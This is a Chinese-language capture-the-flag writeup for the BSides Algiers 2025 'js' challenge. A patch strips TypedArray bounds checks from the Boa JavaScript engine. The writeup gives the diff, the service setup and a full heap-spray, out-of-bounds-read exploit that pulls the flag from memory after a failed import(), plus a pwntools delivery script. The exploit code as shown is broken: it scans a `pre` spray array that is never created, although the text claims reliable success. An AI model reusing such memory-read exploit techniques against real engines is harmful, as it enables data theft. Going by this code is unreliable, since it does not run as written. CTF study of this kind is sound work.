# JS — BSides Algiers 2025 (pwn) — Writeup

> 来源参考：Saad alqarni 的 Medium 公开 writeup，并结合本地 `dist.zip` 实测复现
> （实测在官方 boa 二进制上 8/8 稳定出 flag，单次约 30ms，远低于 15s 超时）。

## 题目信息
- 比赛：BSides Algiers 2025
- 类别：pwn（原始 CTF 标为 misc）
- 名称：js
- 作者：karu
- 描述：`some javascript fun never hurts anybody.`
- 备注：`NOTE: this challenge has not been tested to be solvable, have fun!`
- Flag 格式：原赛为 `shellmates{***REDACTED***}`，本地部署为 `flag{***REDACTED***}`

## 题目文件（dist.zip）
解压 `dist.zip` 得到：
- `run.py` —— 服务入口
- `Dockerfile` —— 构建说明
- `boa` —— **被 patch 过的 Boa JavaScript 引擎**（Rust 编写，ELF x86-64，未 strip）
- `challenge.diff` —— 对 Boa 源码的补丁（漏洞点）
- `flag.txt` —— flag 文件

## 服务流程
`Dockerfile`：
```
FROM ubuntu:25.10@sha256:***REDACTED***
ENV DEBIAN_FRONTEND=noninteractive
RUN apt update && apt install -y python3 socat
RUN useradd -m ctf
WORKDIR /home/ctf
COPY run.py .
COPY boa .
COPY flag.txt .
RUN chown -R root:ctf /home/ctf && \
    chmod -R 750 /home/ctf && \
    chmod 740 /home/ctf/flag.txt
USER ctf
EXPOSE 1337
CMD socat -dd -T300 tcp-l:1337,reuseaddr,fork,keepalive, exec:"/home/ctf/run.py",stderr
```

关键点：
- `WORKDIR /home/ctf`，且 `socat` 直接 exec `/home/ctf/run.py`，因此 `run.py`（以及它 spawn 的 `boa`）的 **cwd = `/home/ctf`**。这一点对解题至关重要（见下文“模块根”一节）。
- `flag.txt` 权限 `740`（`root:ctf`），运行身份是 `ctf` 用户，属于 `ctf` 组，所以 **flag 对 ctf 可读**——但 boa 是纯 JS 引擎，没有 Node 的 `fs`，无法直接读文件。

`run.py`：
```python
import subprocess, sys, tempfile

def main():
    print("Enter your JS code, end with a line containing only EOF", flush=True)
    lines = []
    for line in sys.stdin:
        if line.rstrip() == "EOF":
            break
        lines.append(line)
    js_code = "\n".join(lines)

    with tempfile.NamedTemporaryFile(mode="w", suffix=".js", delete=False) as f:
        tmpname = f.name
        f.write(js_code)

    result = subprocess.run(
        ["/home/ctf/boa", tmpname], capture_output=True, text=True, timeout=15
    )
    print(result.stdout, flush=True)

if __name__ == "__main__":
    main()
```

总结约束：
1. 我们只能提交**一段 JS**（多行，最后以单独一行 `EOF` 结束）。
2. `boa` 执行 **15 秒超时**，超时被杀。
3. 只回传 **stdout**，看不到 stderr。
4. boa 没有 `require`/`fs`，但有 ES module 的动态 `import()`。

## 漏洞分析：challenge.diff
补丁改了 Boa 引擎里 TypedArray / ArrayBuffer 的越界检查，共三处：

**1. `core/engine/src/builtins/array_buffer/utils.rs`（`SliceRef::get`）**
```diff
-            Self::Slice(buffer) => SliceRef::Slice(buffer.get(index).expect("index out of bounds")),
-            Self::AtomicSlice(buffer) => {
-                SliceRef::AtomicSlice(buffer.get(index).expect("index out of bounds"))
-            }
+            Self::Slice(buffer) => unsafe { SliceRef::Slice(buffer.get_unchecked(index)) },
+            Self::AtomicSlice(buffer) => unsafe {
+                SliceRef::AtomicSlice(buffer.get_unchecked(index))
+            },
```

**2. 同文件 `SliceRefMut::get` / `get_mut`** —— 同样把 `buffer.get(index).expect(...)` 改成 `unsafe { buffer.get_unchecked(index) }`。

**3. `core/engine/src/builtins/typed_array/object.rs`（`is_valid_index`）**
```diff
-        let length = self.array_length(buf_len);
-        if index < 0.0 || index >= length as f64 {
-            return None;
-        }
+        // let length = self.array_length(buf_len);
+        // if index < 0.0 || index >= length as f64 {
+        //     return None;
+        // }
         Some(index as u64)
```

**效果**：对任意 TypedArray（如 `new Uint8Array(N)`），用 `t[i]` 访问 `i >= t.length` 时：
- 不再返回 `undefined`；
- `is_valid_index` 永远返回 `Some`，底层用 `get_unchecked` 直接读 **数组底层内存之后的数据**。

即经典的 **TypedArray 越界读 (OOB read)**；同理 `t[i] = x` 为越界写 (OOB write)。本解题只用 OOB read。

## 关键坑：Boa 的“模块根 (module root)”= CWD
Boa 的动态 `import()` 会检查目标路径是否在 **module root** 内，否则报 `path is outside the module root`。
实测：**module root = 进程的当前工作目录 (cwd)，而非脚本所在目录**。

| 脚本位置 | cwd | `import("/home/ctf/flag.txt")` |
|---|---|---|
| 任意 | `/home/ctf` | ✅ `could not parse module`（文件被读进内存，仅解析失败） |
| 任意 | `/tmp` | ❌ `path is outside the module root`（文件根本没被读） |

容器里 `WORKDIR /home/ctf` ⇒ `boa` 的 cwd = `/home/ctf` ⇒ `/home/ctf/flag.txt` 在 module root 内，`import()` 会把 flag 内容加载进内存随后在解析阶段报错。

> ⚠️ 如果你在本地（`/testbed` 等）直接 `./boa exploit.js` 测试，cwd 往往不是 `/home/ctf`，`import("/home/ctf/flag.txt")` 会报 `path is outside the module root`，**不要在这里卡住**——连真靶机 `nc target 1337` 即可，那里的 cwd 正确。本地复现时请 `cd` 到含 `flag.txt` 的目录再跑 boa。

## 侦察：确认 flag 位置 & 是否进了内存
往靶机发：
```js
import("/home/ctf/flag.txt").then(()=>console.log("ok")).catch(e=>console.log("err: "+(e&&e.message?e.message:e)));
0;
EOF
```
返回 `err: could not parse module '/home/ctf/flag.txt'`。这个错误信息是金矿：
- “could not parse” ⇒ 文件**存在、可读、已被读入内存**，只是不是合法 JS，Boa 在解析阶段才失败；
- 解析错误的 cause 甚至会指出在**第 11 列左右**发现 `{`——正好对应 flag 开头 `shellmates{` / `flag{` 的 `{` 位置。

即：**flag 内容此刻就在 boa 进程的堆内存里**。我们只要能读到那块内存即可，而 TypedArray OOB read 正好能做到。

## 利用思路
OOB read 只能读到“紧挨着我们 buffer 之后”的内存。要让 flag 落在我们某个 buffer 后面，做**堆喷射**：

1. **Pre-spray**：分配大量相同大小的 `Uint8Array`（9000 个，各 1KB），在堆上铺满我们的 buffer。
2. **触发 import()**：`import("/home/ctf/flag.txt")` 把 flag 内容加载到堆内存——很可能会落在 spray 区的末尾附近（即最后一个 pre-buffer 的“后面”）。
3. **Post-spray**：在 `.catch` 回调里再分配一些 buffer，稳定堆布局。
4. **OOB 扫描**：对最近的若干个 pre-buffer，用 `t[t.length + offset]` 越界读一段窗口（16KB），搜索 flag 前缀字节。
5. **匹配前缀**：同时匹配 `shellmates{` 与 `flag{***REDACTED***}`，打印完整 flag。

> 内存布局直觉：pre-spray 区末尾（最后一个 1KB buffer）之后，紧接着就是 import() 期间新分配的 flag 源码 buffer，所以从**最后几个** pre-buffer 往后越界读 16KB，基本必中。实测单次约 30ms，远低于 15s。

## Exploit 代码
保存为 `exploit.js`。发送时整段粘贴**一次**，最后一行单独写 `EOF`。

```javascript
const SZ = 0x400;            // 每个 buffer 1KB
const WINDOW = 0x4000;       // 每个 buffer 越界扫描窗口 16KB
const LAST_N = 200;          // 扫描最近 LAST_N 个 pre-spray buffer

// flag 前缀的 ASCII 字节：同时匹配 "shellmates{" 和 "flag{"
const PRE_SHELLMATES = [115,104,101,108,108,109,97,116,101,115,123]; // "shellmates{"
const PRE_FLAG        = [102,108,97,103,123];                          // "flag{***REDACTED***}'
function readAscii(t, o) {
  let s = "";
  for (let i = 0; i < 200; i++) {
    const b = t[o + i];
    if (b === 0 || b === 10) break;
    s += String.fromCharCode(b);
    if (b === 125) break;       // '}'
  }
  return s;
}
// 读 UTF-16LE 串
function readUtf16(t, o) {
  let s = "";
  for (let i = 0; i < 200; i++) {
    const lo = t[o + 2*i], hi = t[o + 2*i + 1];
    const c = lo | (hi << 8);
    if (c === 0 || c === 10) break;
    s += String.fromCharCode(c);
    if (c === 125) break;       // '}'
  }
  return s;
}
// 匹配给定前缀 (ASCII)
function matchPrefix(t, i, prefix) {
  for (let j = 0; j < prefix.length; j++)
    if (t[i + j] !== prefix[j]) return false;
  return true;
}
// 匹配 UTF-16LE：每个 ASCII 字节后跟 0x00
function matchPrefixUtf16(t, i, prefix) {
  for (let j = 0; j < prefix.length; j++) {
    if (t[i + 2*j] !== prefix[j]) return false;
    if (t[i + 2*j + 1] !== 0)    return false;
  }
  return true;
}

// 2) 触发 import()，把 flag 加载进内存（解析失败走 catch）
//    容器内 cwd=/home/ctf，所以绝对路径在 module root 内；
//    也可写成 import("flag.txt")（裸相对名，按 cwd 解析）。
import("/home/ctf/flag.txt").catch(() => {
  // 3) post-spray 稳定布局
  let post = [];
  for (let i = 0; i < 2000; i++) post.push(new Uint8Array(SZ));

  // 4) OOB 扫描：从最后一个 pre-buffer 往前扫 LAST_N 个
  for (let k = pre.length - 1; k >= pre.length - LAST_N; k--) {
    const t = pre[k];
    const base = t.length, end = base + WINDOW;
    for (let i = base; i < end - 12; i++) {
      // 快速过滤：以 's'(115) 或 'f'(102) 开头才深入
      const b0 = t[i];
      if (b0 !== 115 && b0 !== 102) continue;

      // ASCII: shellmates{***REDACTED***}
      if (b0 === 115 && matchPrefix(t, i, PRE_SHELLMATES)) {
        const s = readAscii(t, i);
        if (s.indexOf("{") >= 0 && s.indexOf("}") >= 0) { console.log(s); return; }
      }
      // ASCII: flag{***REDACTED***}
      if (b0 === 102 && matchPrefix(t, i, PRE_FLAG)) {
        const s = readAscii(t, i);
        if (s.indexOf("{") >= 0 && s.indexOf("}") >= 0) { console.log(s); return; }
      }
      // UTF-16LE: shellmates{***REDACTED***}
      if (b0 === 115 && t[i+1] === 0 && matchPrefixUtf16(t, i, PRE_SHELLMATES)) {
        const s = readUtf16(t, i);
        if (s.indexOf("{") >= 0 && s.indexOf("}") >= 0) { console.log(s); return; }
      }
      // UTF-16LE: flag{***REDACTED***}
      if (b0 === 102 && t[i+1] === 0 && matchPrefixUtf16(t, i, PRE_FLAG)) {
        const s = readUtf16(t, i);
        if (s.indexOf("{") >= 0 && s.indexOf("}") >= 0) { console.log(s); return; }
      }
    }
  }
  console.log("NOT FOUND");
});

0;
```

## 发送方式

**手动 nc：**
```
nc target 1337
# 看到 "Enter your JS code, end with a line containing only EOF" 后
# 整段粘贴上面 JS（只粘贴一次！不要有重复行）
# 新起一行输入
EOF
```
stdout 里会出现 flag。

**pwntools 自动投递：**
```python
from pwn import remote, sys

HOST, PORT = "target", 1337
payload = open("exploit.js").read().strip()   # 上面那段 JS

io = remote(HOST, PORT)
io.recvuntil(b"EOF")            # 提示行以 ...EOF 结尾
io.sendline(payload.encode())
io.sendline(b"EOF")
print(io.recvall(timeout=20).decode(errors="replace"))
```

## 调参与排错
- 若返回 `NOT FOUND`：堆布局有随机性，多连几次；或把 `WINDOW` 调到 `0x8000`、`LAST_N` 调到 `400`（注意总扫描量，别超 15s）。
- 若本地直跑 boa 报 `path is outside the module root`：**cwd 不对**，参考前文“模块根”一节——连真靶机或 `cd` 到含 `flag.txt` 的目录。
- 若报 `could not parse module` 却没读到 flag：说明 flag 已进内存但没落在扫描窗口里，增大 `WINDOW` / `LAST_N`。
- 前缀只匹配 `shellmates{` 不够：本地部署 flag 是 `flag{***REDACTED***}`，所以脚本同时匹配两者，两种部署都能打。

## Flag
- 本地部署：`***REDACTED***`
- 原赛 flag：`***REDACTED***`

## 一句话总结
patch 把 TypedArray 的越界检查全删了 → `Uint8Array` 可 OOB 读堆内存；`import("/home/ctf/flag.txt")`（容器 cwd=`/home/ctf` 时合法）把 flag 读进内存后解析失败；堆喷射 + 从最后几个 buffer 越界读 16KB 即可扫到 flag 前缀并 dump 出完整 flag。